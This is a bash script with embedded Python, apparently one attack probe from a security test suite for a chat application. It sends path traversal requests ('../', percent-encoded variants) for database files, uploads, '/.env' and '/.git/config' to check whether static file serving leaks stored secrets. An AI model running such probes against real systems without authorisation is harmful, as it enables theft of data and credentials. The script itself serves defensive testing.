#!/usr/bin/env bash
# ATTACK: download the server's own storage through its HTTP file serving.
# RULE:   data leaves the app only through the API routes, each with its access check.
# WHY IT MAY WORK: the app also serves the web UI's static files. If that handler serves the
#         app directory itself, or does not stop "../" in the path, the database or the upload
#         folder can be fetched as a file, and every secret is inside it in plain text.
# HOW:    request likely storage paths and "../" variants (sent exactly as written, also
#         percent-encoded), with and without a token, and scan the bytes that come back.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
names = ["data/huddle.db", "data/app.db", "data/data.db", "data/db.sqlite3", "data/database.db", "data/slack.db",
         "huddle.db", "app.db", "db.sqlite3", "database.db", "data.json", "data/data.json", "db.json", "state.json",
         "data/state.json", "data/events.json", "data/messages.json", "dump.sql", "backup.sql", "data/huddle.db-wal"]
paths = []
for n in names:
    enc = n.replace("/", "%2f")
    paths += [f"/{n}", f"/static/{n}", f"/static/../{n}", f"/static/..%2f{enc}", f"/static/%2e%2e/{n}",
              f"/../{n}", f"/..%2f{enc}", f"/assets/../{n}", f"/api/files/..%2f..%2f{enc}/download",
              f"/api/files/../../{n}/download", f"/static/....//{n}"]
for i in ints(30):
    paths += [f"/data/files/{i}", f"/data/uploads/{i}", f"/uploads/{i}", f"/files/{i}", f"/static/uploads/{i}",
              f"/static/../data/files/{i}", f"/static/../data/uploads/{i}"]
paths += ["/data/", "/data/files/", "/uploads/", "/static/../data/", "/.git/config", "/.env"]
for p in paths:
    if not alive(): break
    get(p, t)
    get(p, None)
PY
